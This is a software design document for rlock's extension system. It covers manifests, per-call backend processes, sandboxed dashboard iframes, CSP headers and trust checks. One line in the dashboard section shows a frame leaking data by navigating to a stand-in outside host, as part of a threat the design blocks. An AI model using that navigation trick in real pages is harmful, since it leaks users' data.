# Design: extensions

This page says how a feature is added to rlock without a change to its core, and why it is built this way. The guide for someone who writes one is [extensions.md](../extensions.md).

## What an extension is

A folder with a manifest, and any of these parts:

| Part | What it adds |
|---|---|
| Commands | `rlock <name> ...`, with their pages in `rlock help` |
| Tools | tools of `rlock mcp` |
| Settings | its own settings in the global `config.json` |
| Background work | a program that runs for as long as the dashboard does |
| Dashboard | pages and panels, and requests that only they can make |

There are two kinds, with one manifest and one contract.

| | Bundled | Third-party |
|---|---|---|
| Where it is | a package under `extensions/` in this module, compiled in | `extensions/<name>/` beside the global `config.json` |
| Who wrote it | the maintainers, reviewed like the core | anyone. It is a program that runs as you |
| Off | by default | by default |
| Switched on by | `"extensions": {"<name>": true}` in the global config | the same |

`go install github.com/pubhond/rlock@latest` gives a program with the bundled ones in it. The catalog is the first.

## One switch, in one place

```json
{
  "extensions": {
    "catalog": true,
    "hello": {"on": true, "greeting": "Good morning"}
  }
}
```

- Only the global `config.json` counts. `extensions` in a project's `.rlock.json` is ignored, like `features`.
- A value is `true`, `false`, or the extension's settings with `"on"`. A setting that the manifest does not name is an error, so that a typing mistake shows.
- `"features": {"catalog": true}` keeps working and means the same as `"extensions": {"catalog": true}`. When both are there, `extensions` wins.
- rlock never installs, downloads or updates an extension. You put the folder there, and you name it in the config. A folder that is there but not named does nothing.

An extension that is off costs nothing: its manifest is not read for a third-party one, none of its code runs, and it is not in `rlock help`, the MCP tools or the dashboard. Its command only says how to switch it on, as `rlock catalog list` does today. `rlock help all` shows the bundled ones, as it does now. `rlock extensions` lists what is installed and what is on.

## The manifest

`extension.json`, the same for both kinds. A bundled one embeds it.

```json
{
  "name": "hello",
  "api": 1,
  "version": "0.1.0",
  "about": "Greets, as an example",
  "run": "hello.sh",
  "commands": [
    {"name": "hello", "group": "Examples", "short": "say hello", "usage": ["hello [-json] [name]"],
     "text": ["Greets the name, or the world."], "examples": [{"command": "hello rlock", "does": "greet rlock"}]}
  ],
  "tools": [
    {"name": "hello_say", "description": "Greets a name.", "read_only": true,
     "input": {"type": "object", "properties": {"name": {"type": "string"}}}}
  ],
  "settings": [{"name": "greeting", "about": "the word before the name", "example": "\"Hi\""}],
  "background": {"args": ["watch"]},
  "dashboard": {
    "views": [{"id": "hello", "label": "Hello"}],
    "panels": [{"id": "last", "on": "now", "title": "Last greeting"}],
    "script": "ui.js",
    "style": "ui.css"
  }
}
```

- `name` is the folder's name: small letters, digits and dashes.
- `api` is the number of the contract below. rlock accepts its own number and lower ones, and refuses a higher one with the version that is needed.
- A field that rlock does not know is an error. A new field raises `api`, so an older rlock says "needs a newer rlock" and not something confusing.
- A command or tool with the name of one of the core, or of an extension that loaded before it, stops the extension from loading. The core is never shadowed. Bundled ones load first, the rest by name.

## The backend contract

Four calls. An extension answers those that its manifest asks for.

| Call | Gets | Gives back | Limit |
|---|---|---|---|
| `command <name> [args]` | the terminal | an exit code | none: you can stop it |
| `tool <name>` | the arguments as JSON | a JSON value, or an error | 5 minutes, 1 MB |
| `http` | one request as JSON: method, path, query, body | status and a JSON body | 10 seconds, 1 MB each way |
| `background` | nothing | runs until it is told to stop | started again after a crash, with longer waits, at most 5 times an hour |

**A bundled extension** is a Go value with these four as methods. The core keeps a list of `name → manifest and a function that makes the value`. The function is called the first time a call arrives, so nothing of an extension runs before that, and never when it is off. The core gives it a `Host`: the config, the flag parsing and help of the core, and what the dashboard already measures.

**A third-party extension** is the program that `run` names. rlock starts it once for each call and it ends with the call:

```
<run> command hello -json rlock
<run> tool hello_say          # arguments on standard input, the result on standard output
<run> http                    # the request on standard input, the answer on standard output
<run> background
```

It gets these variables:

| Variable | What it is |
|---|---|
| `RLOCK_EXT_API` | the number of the contract that this rlock speaks |
| `RLOCK_EXT_NAME` | its name |
| `RLOCK_EXT_DIR` | its own folder, with the manifest |
| `RLOCK_EXT_STATE` | a folder for what it keeps, `extensions/<name>` in rlock's state folder, made by rlock with mode `0700`. See [paths](paths.md#folders-of-extensions) |
| `RLOCK_PATH_<NAME>` | **not built yet**, it comes with a later stage of [paths](paths.md#folders-of-extensions): each data folder that the config gives it |
| `RLOCK_EXT_SETTINGS` | its settings from the config, as JSON |
| `RLOCK_BIN` | the rlock that started it |

What a third-party backend may ask of rlock is the command line: `"$RLOCK_BIN" status -json`, `"$RLOCK_BIN" run -- ...`. That is the interface that is already documented and kept stable. There is no second one to keep in step.

Both kinds sit behind the same Go interface in the core: for a third-party one, an adapter turns each method into a process. So the core has one code path for commands, tools, requests and background work, and does not know which kind it talks to.

### Why this way

- **Go cannot load code from a folder** in a way that works everywhere. Its `plugin` package is Linux and macOS only, needs the exact compiler and dependencies of the host, and cannot unload. So code in the program has to be compiled in, and code in a folder has to be another program.
- **One process for each call, not one that stays.** rlock has no daemon: most of what it does is one command that ends. A process for each call needs no handshake, no reconnect and no cleaning up, and a crash or a hang is one failed call. It costs a few milliseconds for each dashboard request, which a page that asks every few seconds does not notice.
- **The same manifest for both**, so that the help, the tool list and the dashboard are built from data and never ask whether something is bundled.

### Rejected

| Idea | Why not |
|---|---|
| Go `plugin` | not portable, see above |
| WebAssembly, or a script language inside rlock | needs a runtime that the standard library does not have |
| A long-lived process that speaks JSON-RPC | state, restarts and half-open pipes, for a saving that nobody needs yet |
| Any `rlock-<name>` on `PATH` becomes a command, like Git | then putting a file somewhere switches it on, without the user naming it, and it has no help, tools or page |
| Extensions named in `.rlock.json` | a cloned project could then run a program of its choice |
| A store, or `rlock extensions install <url>` | rlock would fetch and run code. You do that yourself, with Git |

## What keeps a broken one from doing harm

- A third-party call is a process in a group of its own. At its limit rlock stops the whole group and reports the call as failed, and when a call ends, what is left of its group is stopped too. Something that moved itself out of the group is not found: this is tidiness, not containment. An answer above 1 MB ends the call as failed, and only the first 2 KB of standard error are kept.
- A call from the dashboard or MCP never holds the lock. Only `rlock run` does, and an extension that wants a turn calls it like anyone else.
- A bundled extension's request handler runs behind a recover and the same time limit: a panic is one failed request.
- A manifest that is wrong, or a program that is missing, switches that one extension off with one line on standard error, and in `rlock extensions`. Everything else works.
- Background work runs under the dashboard, not under a job, and is stopped with it. One whose settings, manifest or program changed is stopped and started anew within half a minute. One that ends is started again after 5 seconds, then 30 seconds, 2 minutes and 10 minutes, and at most 5 times an hour.

What it does not do: a third-party extension is a program that runs as you, with your files and keys. rlock checks who may change it, not what it does. See [Trust](#trust).

## The dashboard

`GET /api/extensions` lists the extensions that are on and have a dashboard part. The page adds their views to the navigation and their panels to the named page. Nothing else about an extension is in the page until you open one.

Requests of an extension go to `/api/ext/<name>/...` and nowhere else; the core calls `http` for each. The rules that the dashboard already has stay around them: only local host names, no changing request from another origin, and the login. Two more hold here, for GET as well, because a request starts a program: it must carry the header `X-Rlock-Page`, which only the dashboard's page sends and another website cannot add without being asked first, and the browser must not say that it comes from another site. Only GET and POST are passed on. An author is still told that a GET must not change anything. At most 4 requests of one third-party extension run at once; more get `429`.

These rules are about browsers. A program on the same machine is not a browser: it can send any header. Against that stands the [login of the dashboard](../dashboard.md#sign-in), which every request passes first, also those of the frames and of the catalog that change something. The frame's document and a bundled script are loaded by address, so they need the cookie only; they hold nothing of the user. A frame never holds either part of the login: the page around it makes its requests.

**Third-party: a frame that can reach nothing but its own backend.**

- The view is `<iframe sandbox="allow-scripts">` of `/ext/<name>/frame`. That document is made by rlock: the extension's script and style are put inside it, with a small `rlock` object.
- The answer carries `Content-Security-Policy: sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; form-action 'none'; base-uri 'none'; frame-ancestors 'self'`. So the frame has an origin of its own even when someone opens its address directly, and it cannot fetch anything, show a picture from another website, send a form or open a window.
- Because its origin is not the dashboard's, the browser does not let it read the dashboard's page or the answer of any `/api/...` request, and the dashboard refuses its changing requests as coming from another origin.
- The one way out is a message to the page around it: `rlock.get(path)` and `rlock.post(path, body)`. The page knows which frame spoke from the window that sent the message, not from what the message claims, and passes it to `/api/ext/<that name>/<path>` only. A path is words of letters, digits, `_` and `-` with `/` between them; the page and the server both refuse anything else, such as `..`.
- The settings are not given to the page, because they may hold a key, and the frame's document needs only the cookie of the login, which a browser sends to every port of the host. The backend has them and passes on what the page needs.
- `rlock` also gives the colours of the dashboard as CSS variables, a call when the dashboard has new data, and it tells the page how tall the frame wants to be.

**A frame may still send itself to another address.** `sandbox` allows a frame to navigate itself, and `location = "https://other.example/?" + data` would carry data out. Two rules stand against that, because the specifications and the browsers do not clearly agree on which one counts:

- The dashboard page is served with `Content-Security-Policy: frame-src <its own address>/ext/`. Browsers apply the `frame-src` of the page around a frame to what is loaded into it.
- By the text of the HTML and CSP specifications, a navigation is checked against the policy of the document that started it. For a frame that sends itself away that is the frame's own policy, where `default-src 'none'` stands in for `frame-src`.

With both, the frame can only be sent to an address under `/ext/` of the dashboard: another frame document or the script of a bundled extension, and neither changes anything. We read this in the specifications. Tried by hand in headless Chromium 161 with the example: the frame cannot open another website or the dashboard, cannot send a request itself, cannot read the storage of the page and cannot move the page around it. The tests check that both headers are sent.

**What the frame is for.** It protects the dashboard, its requests and the other extensions from an extension's page. It does not keep data from the extension's author: the backend of the same extension is a program with the network, and the page can hand it anything it sees of its own.

So two extensions cannot see each other, and neither can make the core's requests, such as approving a download.

**Bundled: in the page.** A bundled extension's script is loaded as a script of the page, the first time one of its views or panels is shown, and registers its views with `rlock.extend(name, {...})`. It can use what the page has (its elements, its data, its table and chart helpers). This is the same trust as the Go code beside it: it is in this repository and reviewed with the core.

### Why two ways in the page

A frame is the only thing in a browser that really separates scripts. But the catalog page uses the dashboard's own tables, filters and refresh, and a frame cannot share those: it would carry a copy of them. So code that is reviewed with the core runs in the page, and code that is not runs in a frame. The manifest and the `/api/ext/<name>/` requests are the same for both.

### Rejected

| Idea | Why not |
|---|---|
| Third-party scripts in the page, as Paseo does | one script could then approve downloads, read every project's commands and change what the page shows. Paseo's client is an app with a module allow-list; a web page has no such thing |
| A frame that shares the origin (`allow-same-origin`) | it could reach into the page around it |
| Letting the frame load its files by address | with an origin of its own it may not, and allowing that would open the way to other addresses too |
| Letting an extension add its own routes anywhere | one prefix for each extension is what makes "only its own backend" checkable |

## Trust

- Bundled extensions are part of rlock.
- A third-party extension is **trusted code**: as much as a shell script you run. rlock does not sandbox its backend. The frame limits its page, not its program.
- rlock refuses one when someone else can change the manifest or a file that the manifest names (the program, the script, the style): they and every folder from `extensions` down to them must be owned by you or root, not writable by group or others, and not a link. `run` may not leave the folder. Other files in the folder, such as a library that the program loads, are not looked at. That is a check against a careless install, not against the extension.
- Nothing in a project folder can add, enable or configure one. A job can still write into your config folder, as it can write anywhere you can: rlock does not separate a job from you, see [SECURITY.md](../../SECURITY.md).

## What is not in version 1

- **A place where runs may go** (`-target`). EC2 and RunPod take part in deciding where a run goes, bring the project there and bring results back. That needs more than this contract has, so they stay in the core, see [EC2](#ec2).
- Advice in the Claude Code hook.
- A change to what `rlock run` does before or after a command.

These are left out until something needs them, because each is a promise to keep.

## EC2

EC2 and RunPod stay in the core for now. They do not fit the contract of version 1, and the part that would fit is the small part.

What they are made of, and where it lives today:

| Part | Where | Fits an extension of version 1? |
|---|---|---|
| The commands `rlock ec2 ...` and `rlock runpod ...`, with their help | `ec2cmd.go`, `main.go`, `help.go` | yes |
| Their part of the Machines page | `dashboard/ec2.go`, `dashboard/dashboard.go` | yes, as a panel |
| `rlock run -target ec2\|runpod`, with `-cores`, `-memory-mb`, `-parts`, `-inputs` and `-worker` | `main.go`, `batch.go`, `batchjobs.go` | no: an extension cannot add a place to `rlock run`, or flags to it |
| A run that waits here moves to the worker when it has room | `handoff.go`, inside the wait for the lock | no: nothing of an extension runs while a command waits for its turn, on purpose |
| The question before a paid start, and the advice to agents | `hook`, `match/starts.go` | no, and it should not: see below |
| Jobs of the worker in the history, and interruptions | `dashboard/ec2.go` writes the core's history | no: an extension has no way to write history |
| The job that removes a forgotten worker (launchd) | `ec2cmd.go`, `service` | no |

The code that talks to AWS and RunPod is already a package of its own (`ec2`, about 8 000 lines) that the core calls in a few places. What is left in the core is the glue above, about 1 000 lines, and that glue is the part that does not fit.

Moving only the commands and the panel would make one feature live in two places, with two switches, and nobody would gain from it: without `ec2.json`, `ec2-adhoc.json` or `runpod.json` these commands already say that they are not set up and start nothing, and the help only names them in its one line of what is left out.

### What is missing

An extension point for **a place where a run can go**. It would need, in a later version of the contract:

1. `places` in the manifest: a name for `-target`, whether it costs money, and the flags it adds to `rlock run`.
2. Calls for it: can it take this run now (asked while the run waits, so it must be fast and must not be able to hold the wait up), send the project and start the run, follow it, bring results back.
3. A way to record its jobs in the history, so that `rlock job` and the dashboard show them like the others.
4. The words for the hook's advice.

Each of these is a promise to every extension, and today there would be one user of it that is compiled in anyway. So it is not added only to make EC2 look like an extension. The second computer over SSH (`-target pc`) is the same kind of thing, and the point should be designed against both when there is a real third place to add.

**The question before a paid start stays in the core in any case.** It is a safety rule (an agent must not start a machine that costs money), and it has to hold when an extension is off, broken or slow. A place from an extension would declare `paid`, and the core would ask.

### What could be done without a new contract

If a smaller core matters more than one place for one feature: `rlock ec2` and `rlock runpod` (status, list, collect, cancel, up, down) can become commands of a bundled extension with `ec2.json` and the other files as its switch, exactly as `features.catalog` still switches the catalog. Nothing is gained in what loads, since Go links the package either way. That is better done together with the place than before it.

## How it was built

1. `ext`: manifest, rules, the switch in the config, `rlock extensions`.
2. The bundled side: commands and help from manifests. Move the catalog's commands.
3. Tools of `rlock mcp` from manifests. Move the catalog's.
4. `/api/ext/<name>/` and `/api/extensions`. Move the catalog's requests and its page.
5. The third-party side: the process adapter, the frame, background work, and `examples/extensions/hello` with its tests.

Each step left the tests passing, and every command, flag, exit code and file from before keeps working.
